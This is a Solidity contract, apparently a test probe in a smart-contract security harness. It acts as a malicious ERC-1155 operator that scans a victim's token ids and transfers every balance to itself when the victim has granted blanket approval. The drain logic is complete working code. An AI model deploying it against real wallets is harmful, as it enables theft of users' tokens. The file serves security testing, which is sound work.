// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IProbe} from "../../core/IProbe.sol";
import {IERC1155Like} from "../INftApproval.sol";

/// @title Erc1155OperatorDrainProbe - "a malicious operator drains a victim's ERC-1155 balances"
///        (nft.erc1155.operator-drain).
/// @notice Same blanket-approval abuse as the ERC-721 drainer, for the ERC-1155 standard: the
///         victim granted an operator `setApprovalForAll`, so that operator can move any of the
///         victim's balances with `safeTransferFrom(victim, anywhere, id, amount, "")`. This probe
///         IS the operator and pulls the full balance of every id it finds to ITSELF.
///
/// FIXTURE-AGNOSTIC (anti-tautology): built from the collection address only. It discovers the
///         victim's non-empty ids generically by scanning `balanceOf(subject, id)` over a bounded
///         window; the SAME code runs on every subject. Success is decided solely by the subject's
///         real approval state (an un-approved operator is reverted by the collection).
///
/// MEASURED-BALANCE VERDICT: the vendor loss oracle reads `balanceOf(address)`, which an ERC-1155
///         does not implement (its balance getter is `balanceOf(address,uint256)`). So the A3
///         ERC-1155 fixtures watch through a read-only `Erc1155BalanceAdapter` (src/nft) that the
///         TEST registers via `watchGetter` on the victim AND on the operator at the same id -
///         oracle-measured basis, src/core untouched. Because this probe pulls to ITSELF, the
///         oracle auto-counts the probe as a gainer: it needs a real attacker-side gain in the
///         same id before a victim loss can count, so an un-approved subject can never be a false
///         positive. `attempt` still returns a self-measured drained flag (real before/after
///         balances) as the plain-mode basis.
///
/// Receives ERC-1155 via `safeTransferFrom`, so it implements the acceptance hooks (returning the
///         canonical magic values). It holds the proceeds as the attacker would.
contract Erc1155OperatorDrainProbe is IProbe {
    uint256 internal constant SCAN = 64;

    IERC1155Like internal immutable collection;

    constructor(address collection_) {
        collection = IERC1155Like(collection_);
    }

    function id() external pure returns (string memory) {
        return "nft.erc1155.operator-drain";
    }

    function attempt(address subject) external returns (bool drained) {
        for (uint256 tokenId; tokenId < SCAN; ++tokenId) {
            uint256 bal = _bal(subject, tokenId);
            if (bal == 0) continue;
            uint256 mine = _bal(address(this), tokenId);
            // the operator move: works iff the subject approved this probe for all.
            try collection.safeTransferFrom(subject, address(this), tokenId, bal, "") {} catch {}
            // drained iff this id really moved to us (victim lost it, we gained it).
            if (_bal(subject, tokenId) < bal && _bal(address(this), tokenId) > mine) {
                drained = true;
            }
        }
    }

    function _bal(address who, uint256 tokenId) internal view returns (uint256) {
        try collection.balanceOf(who, tokenId) returns (uint256 n) {
            return n;
        } catch {
            return 0;
        }
    }

    // --- ERC-1155 receiver (accept transfers to this contract) ---

    function onERC1155Received(address, address, uint256, uint256, bytes calldata) external pure returns (bytes4) {
        return 0xf23a6e61; // bytes4(keccak256("onERC1155Received(address,address,uint256,uint256,bytes)"))
    }

    function onERC1155BatchReceived(address, address, uint256[] calldata, uint256[] calldata, bytes calldata)
        external
        pure
        returns (bytes4)
    {
        return 0xbc197c81; // bytes4(keccak256("onERC1155BatchReceived(address,address,uint256[],uint256[],bytes)"))
    }
}
